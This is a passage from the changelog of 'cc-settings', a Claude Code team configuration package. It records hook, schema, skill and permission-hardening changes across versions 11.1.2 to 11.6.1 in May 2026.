> **Note on caveats:** allow *removals* are deterministic (unmatched → prompt). Deny *additions* match by string/glob, so mid-command flag patterns are best-effort defense-in-depth — they never reduce safety, but shouldn't be relied on as the sole guard. The removals are the robust fix.
>
> **Live reconcile:** the installer's merger preserves user-only `allow` rules, so re-running `setup.sh` will NOT drop the five backdoors from an existing `~/.claude/settings.json` — they must be removed from the live file directly (the new denies *do* propagate via merge). Fresh installs get the hardened set automatically.

## [11.6.1] — 2026-05-26

Hotfix: revert the `WorktreeCreate` / `WorktreeRemove` hooks shipped in v11.6.0. They broke worktree creation. In Claude Code's harness, `WorktreeCreate` is a **provisioning** hook — it is expected to create the worktree and return its path (echo the path to stdout / `hookSpecificOutput.worktreePath`). The v11.6.0 scripts were logging-only and returned nothing, so worktree creation failed with "hook succeeded but returned no worktree path," which broke agent spawning and any `EnterWorktree` flow. A passive, observability-only `WorktreeCreate` hook is not viable in this harness.

### Removed

- **`WorktreeCreate` / `WorktreeRemove` hook wiring** in `config/40-hooks.json` and the scripts `src/scripts/worktree-create.ts` / `worktree-remove.ts`. Both command patterns were added to `DEPRECATED_COMMAND_PATTERNS` (`src/lib/settings-merge.ts`) so the merger prunes any lingering reference from an upgrader's live `settings.json`. Docs reverted in `docs/hooks-reference.md` (the generic event-table rows describing the upstream events remain; only the "we wire these scripts" claims were removed). The worktree tests in `tests/phase2-scripts.test.ts` were removed.

Everything else from v11.6.0 stands: `CLAUDE_CODE_SUBAGENT_MODEL`, the `TaskCompleted` hook, the three new tracked hook events, the three new env vars, the `duration_ms` docs, and the sandbox schema fields are unaffected.

## [11.6.0] — 2026-05-26

Gap-fill bundle adopting verified Claude Code capabilities (v2.1.117–v2.1.147) and closing manifest/schema/doc drift: subagent model routing, TaskCompleted + WorktreeCreate/Remove hooks, three new tracked hook events, three new env vars, `duration_ms` docs, sandbox schema fields.

### Adopted

- **`CLAUDE_CODE_SUBAGENT_MODEL` env var (upstream v2.1.147)** — routes Agent Teams teammate subprocess sessions to Sonnet while the main session keeps its pinned Opus model. Set to `"sonnet"` in `config/10-core.json`; documented in `docs/settings-reference.md` and added to `upstream/claude-code-manifest.json` `knownEnvVars`.
- **`TaskCompleted` hook (upstream)** — wired in `config/40-hooks.json` to `swarm-log.ts complete`, logging task completion to `~/.claude/swarm.log`. Mirrors the existing `TaskCreated` handler. `swarm-log.ts` updated with the new `complete` arg.
- **`WorktreeCreate` / `WorktreeRemove` hooks (upstream)** — new async, fail-open scripts (`src/scripts/worktree-create.ts`, `src/scripts/worktree-remove.ts`) log worktree lifecycle events to `~/.claude/logs/worktree.log`. Pure observability; always exit 0, emit no output that could alter worktree behavior. Wired in `config/40-hooks.json`.
- **`Setup`, `UserPromptExpansion`, `PostToolBatch` hook events** — three events documented upstream but absent from our schema. Added to `HookEvent` enum in `src/schemas/hooks.ts` and to `knownHookEvents` in `upstream/claude-code-manifest.json` (alphabetical order).
- **`CLAUDE_CODE_SHELL_PREFIX` (v2.1.128)**, **`CLAUDE_CODE_SUBAGENT_MODEL` (v2.1.147)**, **`OTEL_LOG_TOOL_DETAILS` (v2.1.117)** — three env vars tracked upstream but missing from our manifest. Added to `knownEnvVars` (alphabetical) and documented in `docs/settings-reference.md`.

### Fixed

- **`duration_ms` in `PostToolUse` / `PostToolUseFailure` docs** — upstream added `duration_ms` (tool execution time, excluding permission prompts and PreToolUse) to both hook payloads in v2.1.119. Documented in the event-specific-variables table in `docs/hooks-reference.md`.
- **Sandbox schema fields** — `src/schemas/settings.ts` `Sandbox` schema was missing `enableWeakerNetworkIsolation` (macOS weaker network isolation for MITM proxy verification) and `filesystem.allowWrite` (list of paths re-allowed inside denyWrite regions). Both were referenced in `docs/settings-reference.md` but rejected by the schema. Added with inline comments.
- **`CLAUDE_CODE_ENABLE_AWAY_SUMMARY` docs** — already in `knownEnvVars` but undocumented. Added row to the env table in `docs/settings-reference.md` (v2.1.110; on by default; set `=0` to opt out).
- **`setup-args` test robustness** — `parseArgs > defaults` asserted `sourceDir` matched `/cc-settings$/`, which failed whenever the suite ran inside a git worktree (path ends in `agent-<hash>`, not `cc-settings`). Loosened to a `toContain("cc-settings")` substring check that holds in both a normal checkout and a worktree.

### Files changed

- `config/10-core.json`
- `config/40-hooks.json`
- `docs/hooks-reference.md`
- `docs/settings-reference.md`
- `src/schemas/hooks.ts`
- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `src/scripts/swarm-log.ts`
- `src/scripts/worktree-create.ts` (new)
- `src/scripts/worktree-remove.ts` (new)
- `src/setup.ts`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `tests/schemas.test.ts`
- `tests/phase2-scripts.test.ts`
- `tests/setup-args.test.ts`
- `CHANGELOG.md`

## [11.5.1] — 2026-05-26

Bug fix: remove the `parallelmax-judge.ts` Stop hook. It spawned a nested `claude -p --model haiku` session on every turn that tripped the parallelmax counter (≥ 5 non-Agent tool calls). That nested session ran the full SessionStart hook chain — so its `PROJECT CONTEXT` banner and the judge's own `<conversation-excerpt> … DELEGATE/OK` prompt leaked onto the user's terminal, looking like "every new terminal starts with this." It was also the only place in the codebase that spawned a nested `claude`, and cost a full extra Claude session per tripped Stop with only debounce-bounded recursion protection.

### Removed

- **`src/hooks/parallelmax-judge.ts`** and its `Stop` wiring in `config/40-hooks.json` (the `Stop` event now runs only `stop-summary.ts`). Delegation enforcement is unchanged in intent: the deterministic, zero-cost `parallelmax-nudge.ts` (PostToolUse, N=8) and `delegation-detector.ts` remain. Docs updated in `docs/hooks-reference.md`, `docs/settings-reference.md`, `MANUAL.md`, and `hooks/README.md`.

### Fixed

- **Installer prunes the stale judge reference automatically.** Added `parallelmax-judge.ts` to `DEPRECATED_COMMAND_PATTERNS` in `src/lib/settings-merge.ts`, so upgraders whose live `settings.json` still carries the old `Stop` group (`stop-summary` + judge) get the judge pruned on the next install rather than firing a dangling reference forever.
- **No duplicate `stop-summary` after a partial prune.** The hook merger previously re-added a partially-pruned user group as a "user extra" even when pruning had collapsed it into a group the team already provides — leaving two `stop-summary` entries. `hooksStrategy` now drops a pruned group that matches a team-provided group. Covered by new cases in `tests/settings-merge.test.ts`.

> Re-run `setup.sh` after upgrading so the installer drops the stale `~/.claude/src/hooks/parallelmax-judge.ts`, prunes the dangling `Stop` reference, and refreshes the `verify-hooks` fingerprint for the new `Stop` block.

## [11.5.0] — 2026-05-25

Sync with Claude Code v2.1.150 plus an audit-driven gap-fill that adds three previously-missing real settings keys our schema didn't accept yet. v2.1.150 itself was internal infrastructure only.

### Adopted

- **`allowAllClaudeAiMcps` managed setting (upstream v2.1.149)** — boolean that loads the claude.ai cloud MCP connectors alongside the locally-configured `managed-mcp.json`. Added to `src/schemas/settings.ts` (sits next to `allowedMcpServers` / `deniedMcpServers`), enumerated in `upstream/claude-code-manifest.json` `knownSettingsKeys`, and documented in `docs/settings-reference.md` with a JSON example. Lets orgs opt into the full claude.ai MCP catalogue without enumerating each connector locally.
- **`cleanupPeriodDays`** — real upstream key (number, default 30, min 1) controlling transcript and orphaned-worktree retention at startup. Previously missing from cc-settings schema so user configs that set it failed the `.strict()` parse. Schema gap-fill flagged during a settings-audit pass against the upstream docs.
- **`enabledMcpjsonServers` / `disabledMcpjsonServers`** — real upstream string-array keys that allow/block specific MCP servers declared in project-level `.mcp.json` files. Distinct from `allowedMcpServers` / `deniedMcpServers` (URL patterns); these match by server name. Same audit-pass gap-fill — both were missing from our schema and manifest.

### Deletions / Native-now-redundant

_None this cycle._ The remaining v2.1.149 bullets are upstream bug fixes (PowerShell `cd` bypass, sandbox worktree allowlist, `find` macOS vnode crash, status-bar effort display, several UI freezes) — no cc-settings code wrapped or asserted on the affected behavior, so nothing to remove.

### Files changed

- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.4.0] — 2026-05-22

New `/nuclear-review` skill ships alongside a self-applied audit pass that closes 11 findings across both audits — MANAGED_SKILLS duplication, `runGit` triplicate, `pad()` consolidation, `readJsonOrNull<T>` type-lie, `Strategy` key threading, safety-net spaghetti, zod-4 deprecations, dead code. Net: −150 LOC of duplication/cruft, +1 skill, +1 lib module, +1 lib export, +2 safety-net helpers. No behavior change in any common path; one interactive-merge UX bug (`"<scalar>"` placeholder) fixed.

### feat: nuclear-review skill — whole-codebase audit + context7 dependency check + Phase 4 docs pass

New `/nuclear-review` skill — unusually strict **whole-codebase** maintainability audit. Structural rubric adapted from `cursor/plugins/cursor-team-kit/skills/thermo-nuclear-code-quality-review` (reported by Eric Zakariasson as Cursor's most-used internal skill); cc-settings extends Cursor's per-diff scope to the whole repo and adds a **context7-driven dependency audit** phase that checks currency, deprecated API usage, role-duplication, and maintainer-recommended usage patterns for every direct dependency, plus a **Phase 4 documentation updates** that keeps CHANGELOG / MANUAL / derived schemas in sync whenever audit findings turn into commits (so audit-driven refactors don't ship as anonymous history). Flags every 1k-line file, thin wrapper, leaked-logic boundary, and pushes "code-judo" moves that delete whole branches instead of rearranging them. Frontmatter declares `requires: [{ mcp: context7 }]` so the installer warns when the MCP server is missing. Sibling to `/review` (per-PR Darkroom checklist) and `/zero-tech-debt` (rework patch to end-state). Skill count 26 → 27 (soft cap still 40). Triggers include "nuclear review", "thermonuclear review", "code judo", "whole codebase review", "harsh maintainability review". Wired into `MANUAL.md` and skill-count references in `CLAUDE.md` / `CLAUDE-FULL.md`.

### refactor: extract MANAGED_SKILLS to src/lib/managed-skills.ts

The 50-entry `MANAGED_SKILLS` array (active list + upgrade-cleanup tombstones) was duplicated verbatim across `src/setup.ts` and `src/lib/status.ts` — every new skill required edits in two places and the duplication had already drifted in prior commits. Extracted to a single `src/lib/managed-skills.ts`; `status.ts` re-exports for callers that already import from it. Net: −114 LOC removed, +70 added, drift risk eliminated. First nuclear-review code-judo finding.

### refactor: nuclear-review hygiene — z.url() + pad() consolidation

Two findings from the first nuclear-review audit applied in one commit:

1. **zod v4 idioms.** Two call sites still used `z.string().url()`, deprecated in zod 4 in favor of the top-level `z.url()`. Swapped `src/schemas/mcp.ts:39` and `src/schemas/hooks.ts:68`.
2. **`pad()` consolidation.** A one-line zero-pad helper was reimplemented in `src/scripts/checkpoint.ts`, `src/scripts/handoff.ts`, and `src/scripts/log-bash.ts`. Lifted from `src/lib/platform.ts` (previously buried as a local inside `getTimestamp`) to a module-level export; the three scripts now import it. Net: −9 LOC across the scripts, single canonical helper.

### refactor: thread key through Strategy in settings-merge

Closes the last deferred finding from the second-pass `/nuclear-review`. `userWinsScalarStrategy` previously called `resolveScalarConflict` with a literal `"<scalar>"` placeholder because the orchestrator didn't pass the key it was iterating over. Visible to anyone running `setup.sh --interactive` with a top-level scalar conflict on an unknown key — the prompt read "<scalar> differs between your settings and team" instead of e.g. "model differs…".

Threaded `key: string` as the first parameter of the `Strategy` type. The orchestrator at `src/lib/settings-merge.ts:451` now passes the current key. `userWinsScalarStrategy` uses it in the `resolveScalarConflict` call; the other four strategies (`permissions`, `hooks`, `env`, `statusLine`) accept it as `_key` because they label their internal sub-prompts with hardcoded paths like `permissions.${k}` already. 20 test call sites in `tests/settings-merge.test.ts` updated to pass the strategy's registered key (`"permissions"`, `"hooks"`, `"env"`, `"statusLine"`, `"model"` for the generic scalar tests).

No behavior change for non-interactive merges. Interactive merge prompts now name the conflicting key.

### refactor: nuclear-review batch 2 — runGit consolidation + pad mop-up + safety-net cleanup

Seven mechanical findings from the second-pass `/nuclear-review`:

1. **`runGitFull` lifted to `src/lib/git.ts`.** New rich-shape variant returns `{ exit, stdout, stderr }` so scripts that need failure inspection or stderr stop rolling their own. Removed the two local copies in `src/scripts/checkpoint.ts` and `src/upstream/scan.ts`. The string-returning `runGit` is unchanged; common-path callers stay simple.
2. **`pad()` consolidation finished.** Two more inline reimplementations dropped from `src/scripts/stop-failure.ts` and `src/scripts/claude-audit.ts` in favor of the canonical export from `src/lib/platform.ts` (the morning pass caught 3; this pass catches the remaining 2).
3. **`safety-net.ts checkRmRf`** — six `$HOME` / `${HOME}` literal comparisons collapsed into `HOME_PATH_PREFIXES` + `isExactHomePath` / `startsWithHomePath` helpers, used in both the BLOCK and ALLOW paths.
4. **`safety-net.ts stripGitGlobalOpts`** — four near-identical regex branches collapsed into a `GIT_GLOBAL_OPT_PATTERNS` array + single loop.
5. Dropped unused `stat` import from `src/scripts/checkpoint.ts`.
6. Deleted stale "Phase 3 will replace…" comment from `src/scripts/session-start.ts` — the replacement shipped in v10.x.
7. Made `cmdList` / `cmdClean` in `checkpoint.ts` async-consistent (`readdir` / `unlink` instead of `*Sync` variants; matches `cmdSave`'s existing pattern).

The `<scalar>` placeholder fix called out as "deferred" in the commit message landed in the next commit (see *thread key through Strategy* entry above). The other deferred item — `claude-audit.ts` date helpers — stays in-file (single consumer; premature to extract).

No behavior change. Typecheck clean, biome clean, lint:skills clean.

### refactor: drop readJsonOrNull&lt;T&gt; type-lie

The `<T>` generic on `src/lib/mcp.ts:readJsonOrNull` was a fiction — callers got `T | null` but the value was actually `unknown` dressed as `T` via a cast inside the function. Every meaningful caller did its own pattern-match or safeParse anyway, so the type parameter only obscured the boundary that v11.3.1's safeParse closure work was meant to guard. Dropped the generic; signature is now `(path: string) => Promise<unknown>`. The four meaningful callers (`src/setup.ts`, `src/lib/status.ts` ×2, `src/lib/settings-merge.ts` ×2 already cast) cast at the call site, making the unsafety visible. Closes finding 3 from the nuclear-review audit. No behavior change.

## [11.3.1] — 2026-05-22

### refactor: dependency review + safeParse boundary closure + upstream sync 2.1.148

Post-11.3.0 cleanup pass driven by a context7 audit of every runtime dependency.

**Dependency review (`@inquirer/prompts`, `yaml`, `zod`)**

- `@inquirer/prompts` ^8.4.2 → `@inquirer/confirm` ^6.0.13. We only ever used `confirm`; the standalone subpackage has a smaller install footprint with no API change beyond the default-import form.
- `yaml`: 3 call sites collapsed through the canonical `src/lib/frontmatter.ts:parseFrontmatter`. New `parseFrontmatterStrict` uses `parseDocument` so the skill linter now reports YAML errors with line, column, and zod error code — e.g. `"BLOCK_AS_IMPLICIT_KEY at line 3, col 14: Nested mappings are not allowed in compact mappings"` instead of a bare message.
- `zod`: dropped the `(Settings as unknown as { shape: ... }).shape` cast in `src/upstream/scan.ts` — zod 4 types `.shape` publicly, no cast needed.

**safeParse at JSON-deserialize boundaries (two commits)**

`~/.claude/settings.json` and `~/.claude.json` are user-controlled. Hot read paths previously cast `JSON.parse(...)` as the expected type without validation. Closed the gap at five sites:

- `src/lib/mcp.ts` — `readMcpFromSettings` validates via `McpServers.safeParse`; logs debug + returns `{}` on failure. `installMcpToClaudeJson` validates team + current reads; logs debug and preserves raw on failure to avoid data loss on forward-compat drift (design choice documented inline).
- `src/lib/audit-hooks.ts` — `auditSettingsFile` validates the hooks block against `HooksBlock`; schema mismatch surfaces as an audit finding (severity `unknown`) instead of crashing the audit.
- `src/setup.ts` — `installSettings` validates via `Settings.safeParse`; fingerprint best-effort on schema failure (forward-compat).
- `src/lib/settings-merge.ts` — `mergeSettingsWithMcpPreservation` validates `userRaw` and `teamRaw` at the top; on schema failure logs debug and proceeds with the raw object.
- `src/lib/status.ts` — sentinel file (`.cc-settings-version`) validates against new exported `VersionSentinel` schema; null fields on failure (treat as absent).

zod 4 string parsing is 14.7× faster than zod 3 per the official benchmark, so the perf cost of validation is negligible at these boundaries.

**Upstream sync 2.1.146 → 2.1.148**

Reviewed every change in Claude Code 2.1.147 and 2.1.148:

- 2.1.148: single Bash exit-code-127 regression fix. Inert for cc-settings.
- 2.1.147: ~35 bug fixes (background sessions, auto-updater, hook `if`-pattern parser, PowerShell, MCP pagination, agent view, slash-command edge cases). Inert.
- 2.1.147 single breaking rename: `/simplify` → `/code-review` with semantics changed (now reports correctness bugs at chosen effort, no longer the cleanup-and-fix command). References updated in `skills/refactor/SKILL.md`, `skills/zero-tech-debt/SKILL.md`, `MANUAL.md` to point at `/zero-tech-debt` (in-diff tightening niche).

Schema surface: no new settings keys, hook events, env vars, agent contracts, or MCP fields. Upstream scanner reports no drift after the bump.

**Other**

- Lint cluster: `bun run lint` now reports 0 warnings (was 4 pre-existing — `parallelmax-judge` optional chain, two template-literal-in-string warnings, one non-null assertion). Auto-fix swept imports + formatting across 10 files.
- Stale doc fix: `docs/consolidation-audits/2026-05.md` marks the web-vitals/performance row as superseded by v11.3.0.

**Tests**

303 (pre-11.3.0) → 349 (after 11.3.0 dep work) → 363 (after safeParse extension). +60 across the post-11.3.0 cycle.

## [11.3.0] — 2026-05-21

### refactor: thermonuclear cleanup — skills 37→26, oracle→explore, mcp.ts split, +unit tests

A six-tier cleanup pass across the whole codebase. Behavior-preserving where it mattered (the golden-migration tests still gate everything); ambitious about structural simplification everywhere else.

**Skills consolidation (37 → 26, freed 11 slots)**

- Retired: `audit` (CLI alias), `lenis` (narrow third-party setup), `share-learning` (gh-CLI wrapper; routing rules relocated to `AGENTS.md`).
- Merged: `create-handoff` + `resume-handoff` → `handoff`; `discovery` + `prd` → `plan-feature`; `ask` + `premortem` + `compare-approaches` → `oracle` (three modes); `tdd` folded into `test`; `cc-sync` + `cc-update` → `cc`; `long-task` folded into `orchestrate`.
- Demoted: `write-a-skill` → `bun run new-skill <name>` CLI + `docs/skill-authoring.md`.

**Agents**

- `agents/oracle.md` merged into `agents/explore.md` (blast-radius workflow, evidence-based answer template, never-speculate principles preserved). `Agent(oracle, …)` references across skills/profiles/docs swept to `Agent(explore, …)`.
- `profiles/maestro.md` slimmed 108 → ~40 lines (deep reference is `agents/maestro.md`).
- `agents/planner.md` inline ADR/trade-off/plan templates replaced with pointers to `docs/architecture-reference.md`, `docs/thread-types.md`, `docs/enhanced-todos.md`.
- Self-Evolving Learnings block centralized in `AGENTS.md`; implementer/planner/reviewer reference it instead of duplicating.
- Frontmatter drift: `maxTurns` caps added to scaffolder/tester/deslopper/reviewer; reviewer gains `isolation: worktree`.

**src/ refactor**

- `src/lib/mcp.ts` split 611 → 177 lines. New `src/lib/settings-merge.ts` exports the 5 merge strategies (`permissionsStrategy`, `hooksStrategy`, `envStrategy`, `statusLineStrategy`, `userWinsScalarStrategy`) and the orchestrator individually — previously private closures.
- `cmdStatus` in `setup.ts` (125-line monolith) refactored into `gatherStatus(): StatusData` (new `src/lib/status.ts` + `status-types.ts`) and `printStatus(data)`.
- Shared `src/lib/frontmatter.ts` extracted — was duplicated across `lint-skills.ts`, `skill-prereqs.ts`, `frontmatter-validate.ts`.
- `src/lib/audit-hooks.ts` now uses `Hook`/`HookGroup` from `src/schemas/hooks.ts` instead of local `RawHook*` interfaces (schema-drift fix).
- `src/lib/skill-prereqs.ts` drops the `unknown` cast on `requires` — uses typed `SkillFrontmatter.requires` directly.
- `src/scripts/lint-skills.ts` slimmed to match `audit-hooks.ts` 5-line CLI wrapper style.
- 34 new unit tests across `tests/settings-merge.test.ts` (per-strategy coverage) and `tests/status.test.ts` (gatherStatus on temp fixtures).

**Rules**

- `rules/web-vitals.md` absorbed into `rules/performance.md` (CLS font fallback metrics, PerformanceObserver debug, budgets table); web-vitals deleted. Cluster went 3 files → 2.
- 5 drift instances canonicalized with 1-line pointers at non-canonical locations: React Compiler memoization rule (`rules/react-perf.md`), `&&` with numbers (`rules/react.md`), defer-awaits (`rules/performance.md`), secret file list (`rules/security.md`), typography utilities (`rules/ui-skills.md`).

**Housekeeping**

- `docs/migration-coexistence.md` deleted (self-archived).
- `config/20-mcp.json` `_comment`/`_status` keys stripped (non-standard JSON); relocated to `docs/settings-reference.md`.
- `src/setup.ts` backup-prune loop parallelized.
- `src/lib/packages.ts` linux/wsl probe branches deduplicated.

**README**

- Tightened 356 → 84 lines. Cut marketing prose, comparison table, philosophy, FAQ. Kept: one-sentence pitch, install, what-gets-installed map, common commands, doc pointers.

**Net**

- 38 files modified, ~720 LOC removed from production code/docs.
- 34 new unit tests (303 → 338 passing).
- Skill library at 26/40 with 14 slots of runway.

## [11.2.1] — 2026-05-19

### fix: implementer briefing contract + sync with Claude Code v2.1.144

The upstream v2.1.144 release is a pure bug-fix window — terminal renderer fixes, background-session crashes, MCP pagination, Windows-only fixes — with no new settings keys, hook types, env vars, or agent contracts to adopt. Patch bump on the manifest only.

The substantive change this release is local: **the `implementer` agent now refuses thin prompts and the skills that orchestrate it now construct real briefings instead of emitting unresolved placeholders.**

**Fixed**

- `agents/implementer.md`: added a `REQUIRED BRIEFING` block to the `description:` (visible to orchestrators at delegation time) and a `Briefing Gate` to the system prompt. The agent now audits its own prompt against a 5-item checklist (user ask verbatim, file paths + line ranges, the concrete change to make, verification command, scope boundary) and refuses to start work with a structured "Briefing incomplete: missing X" reply rather than guessing. `isolation: worktree` means implementer boots in a fresh `origin/main` checkout with zero in-session context — a thin prompt was the dominant cause of regressions.
- `skills/fix/SKILL.md`: the Agent Delegation block previously sent the literal string `[summary from explore]` to implementer — a placeholder no harness interpolated. Replaced with orchestrator instructions that build the briefing from prior agent output before invocation.
- `skills/refactor/SKILL.md`: same anti-pattern (`"Refactor according to plan."`) — same treatment, now instructs the caller to paste the actual planner output.
- `profiles/maestro.md`: replaced `[4] Agent(implementer, "implement based on plan")` with explicit "paste the planner output verbatim" wording.
- `CLAUDE-FULL.md` Delegation section: added a briefing-contract callout under the `implementer` rule pointing at the full contract in the agent definition.

**Skipped (upstream bug fixes, no cc-settings surface)**

Captive-portal startup hang (75s → 15s), terminal rendering corruption fixes (window-resize garble, progressive corruption, VS Code spinner glitches, Windows CJK ghost chars), macOS background-session Full Disk Access regression, image-extension-mismatch crash, `head`/`tail` satisfying read-before-edit, `egrep`/`fgrep`/`git grep`/`git diff` exit-code 1 no longer reported as failure, `/branch` in worktrees, Escape in AskUserQuestion notes, IDE / `applyFlagSettings` model selection, resumed-session model retention, Bedrock/Vertex Opus 1M regression (v2.1.129), `forceLoginMethod`/`forceLoginOrgUUID` remote login, MCP paginated `tools/list` dropping pages, MCP SVG MIME fallback, file-descriptor exhaustion in skill dirs (non-`.md` no longer triggers reloads — beneficial side effect for cc-settings), session-title-from-plugin-monitor, Skill tool headless permission regression (v2.1.141), `claude mcp list` silent failure on bad `.mcp.json`, custom `ANTHROPIC_BASE_URL` Haiku fallback, Windows scrolling in attached bg sessions, terminal-close crash, `!` exec Ctrl+C, agent view shell-command rows, Windows arrow-key in `claude agents`, `/bg` / ←-detach preserving `/add-dir`, in-place-edit Edit/Write refusal after detach, `claude respawn` status, `/resume` forked-from-bg, `claude agents`/`claude logs` hang on unresponsive bg service (10s timeout), bg Bash tasks stuck Running, wake-fail marked as startup crash, markdown links in agents, `spinnerVerbs` post-turn restoration, `claude --bg --name` echo, Ctrl+R rename banner, non-git VCS worktree-isolation guard, `CLAUDE_CODE_PLUGIN_PREFER_HTTPS` add/update regression, `/plugin` post-action navigation, `/doctor` exec-form hint, skill-listing truncation moved to `/doctor`, pre-response stream-stall retry, SDK/headless MCP startup overlap (~2s faster), `/extra-usage` → `/usage-credits` rename (we reference neither), survey follow-up hint.

**Files changed**

- `agents/implementer.md`
- `skills/fix/SKILL.md`
- `skills/refactor/SKILL.md`
- `profiles/maestro.md`
- `CLAUDE-FULL.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.2.0] — 2026-05-18

### feat: sync with Claude Code v2.1.143

Routine upstream sync covering 2.1.140 → 2.1.143. Adopts the new contracts (env vars, settings field, hook output field) so the zod schemas accept them and the docs reference them. Most of the upstream churn in this window is UI/plugin/Windows fixes that have no cc-settings surface.

**Adopted**

- `worktree.bgIsolation: "none"` setting (v2.1.143) — `src/schemas/settings.ts`. Lets background sessions edit the working copy directly without `EnterWorktree`. For repos where worktrees are impractical.
- `terminalSequence` hook output field (v2.1.141) — `docs/hooks-reference.md`. Hooks can emit desktop notifications, window titles, and terminal bells through their JSON output without a controlling terminal. (Docs-only; the zod schema models hook input, not output.)
- 6 new env vars in `knownEnvVars` (manifest) + env-vars table:
  - `ANTHROPIC_WORKSPACE_ID` (v2.1.141) — workspace-scoped workload identity federation
  - `CLAUDE_CODE_PLUGIN_PREFER_HTTPS` (v2.1.141) — HTTPS clone for plugin sources behind SSH-blocking proxies
  - `CLAUDE_CODE_OPUS_4_6_FAST_MODE_OVERRIDE` (v2.1.142) — pin fast mode to Opus 4.6 (default is now Opus 4.7)
  - `CLAUDE_CODE_STOP_HOOK_BLOCK_CAP` (v2.1.143) — cap Stop-hook block-loop length (default: 8)
  - `CLAUDE_CODE_POWERSHELL_RESPECT_EXECUTION_POLICY` (v2.1.143) — opt out of PowerShell ExecutionPolicy Bypass default
  - `CLAUDE_CODE_USE_POWERSHELL_TOOL` — already in the manifest; documentation added for the new Windows-default-on behavior

**Deletions / Native-now-redundant**

None this cycle. The `/loop` redundant-wakeup fix (v2.1.140) and the case-insensitive `subagent_type` matching (v2.1.140) are pure upstream improvements; we have no compensating shims to remove.

**Skipped**

~25 upstream entries: plugin-management UX, Windows-only fixes, `claude agents` CLI flag additions, `/feedback`/`/plugin`/`/web-setup` UI, rewind menu, `MCP_TOOL_TIMEOUT` fix, reactive-compaction internal improvement, hook config error wording, agent color palette, settings hot-reload symlink fix, plugin folder-shadowing warnings — none affect schemas, hooks, or our config surface.

**Files changed**

- Modified: `upstream/claude-code-manifest.json`, `src/schemas/settings.ts`, `docs/settings-reference.md`, `docs/hooks-reference.md`, `src/setup.ts` (VERSION 11.1.4 → 11.2.0), `CHANGELOG.md`

---

## [11.1.4] — 2026-05-13

### fix: statusline ↻time-to-reset suffix renders again

The `↻Xh:XXm` reset countdown next to the ⚡ rate-limit segment had been silently missing since Claude Code's statusline payload settled on Unix epoch *seconds* for `rate_limits.five_hour.resets_at`. Our hook called `Date.parse()` on that integer — `Date.parse(1738425600)` returns `NaN`, so `formatTimeToReset` returned `null` and the suffix was dropped without warning. v11.0.5 shipped the feature with an ISO-string mock and never caught the type mismatch against real Claude Code output.

**Fix**

- `src/hooks/statusline.ts`:
  - `formatTimeToReset` now detects epoch-second input (`> 1e9`), multiplies to ms, and falls back to `Date.parse` for ISO strings (legacy/test compatibility).
  - `Payload.rate_limits.five_hour.resets_at` widened to `number | string`. Added `seven_day` block alongside `five_hour` — the official statusline docs list both windows.

**Verified against three payload shapes**

```
epoch seconds (current)   → ⚡30% ↻3h20m
ISO string (legacy)        → ⚡30% ↻3h20m
past timestamp             → ⚡30%        (suffix correctly suppressed)
```

**Files changed**

- Modified: `src/hooks/statusline.ts`, `src/setup.ts` (VERSION 11.1.3 → 11.1.4)

---

## [11.1.3] — 2026-05-13

### feat: 4 React rules folded in from react-doctor research

Evaluated [millionco/react-doctor](https://github.com/millionco/react-doctor) (static analyzer, 9.1k★) and [aidenybai/react-scan](https://github.com/aidenybai/react-scan) (runtime re-render overlay, 21.3k★) as potential cc-settings adoptions. Verdict on both: **skip the tools, fold the worthwhile rule knowledge directly into our path-conditioned `rules/`**.

**Why skip the tools:**
- **react-doctor** is a CI-time static analyzer; cc-settings is prompt-time guidance. The skill it auto-installs into Claude Code is a 4-line CLI wrapper, not encoded rule knowledge. False positives on Next.js Route Handlers (Issue #206) and unclear React Compiler awareness — both load-bearing for Darkroom projects.
- **react-scan** is broken with React Compiler (Issues #378, #229 — compiler-memoized components misreported, or re-renders go silent). Every Darkroom project runs Compiler, so acting on its output could cause engineers to add explicit `memo`/`useMemo` calls the Compiler then fights. No CI mode, so can't slot into `/lighthouse` or `/qa`. Revisit when RFC #207 + #305 land.

**What we DID fold in (4 rules across 2 files):**

- `rules/react.md` — three new DON'Ts:
  - **Don't cascade setState calls** — consolidate to one setter or derive; cascading fights React's batching and creates stale-closure bugs.
  - **Don't put `useState` / `useEffect` / refs in a Server Component** — Next.js App Router build error; split into Server (fetch) + Client (interact) pair.
  - **Don't make a Client Component `async`** — `'use client'` + `async function` = runtime error; the data fetch belongs one boundary up.
- `rules/react-perf.md` — one new bullet in the React Compiler Note section:
  - Inline JSX literals (`<Button style={{ color: 'red' }} onClick={() => doThing()} />`) are FINE under Compiler. The classic "don't put object/function literals in JSX" advice is pre-Compiler folklore. Don't extract them into `useMemo` / `useCallback` to "fix" something the Compiler already handles.

**What we DIDN'T fold:**

`no-barrel-imports` — already covered by `rules/performance.md`'s "Direct imports over barrels" section.

`react-scan`'s runtime-only signals (real-interaction render counts, context-subscriber blast detection) — no prompt-time rule can substitute for runtime observation. Left as a "revisit later" note.

**Files changed**

- Modified: `rules/react.md`, `rules/react-perf.md`, `src/setup.ts` (VERSION 11.1.2 → 11.1.3)

---

## [11.1.2] — 2026-05-13

### chore: doc pass + deslop residue from v11.1.1

Post-v11.1.1 audit pass caught documentation drift the consolidation left behind, plus residual dead code the deslopper found on a deeper sweep. All structural — no behavior changes.

**Documentation — stale references after v11.1.0 + v11.1.1 cuts**

- `CLAUDE.md` — `src/scripts/` description listed "learning" as an example one-shot script; that file was deleted in v11.1.1.
- `CLAUDE.md`, `README.md` — `bench/` description still claimed "Performance benchmarks + regression gate"; only `bench/prototype/` survives. Updated both to name the surviving directory and note the v11.1.1 retirement.
- `hooks/README.md` — `session-start.ts` row described "recalls learnings"; the script now surfaces an auto-memory pointer (the `learning.ts` recall path was retired in v11.1.1).
- `docs/hooks-reference.md` — same `session-start.ts` row update.
- `docs/hooks-reference.md` "Adding New Hooks" → Best Practices — added a bullet pointing hook authors at the new `src/lib/hook-runtime.ts` helpers (`readHookInput`, `readState`, `writeState`, `runHook`) with the three parallelmax hooks named as reference implementations.

**Dead code — `ensureNpmGlobal` function body**

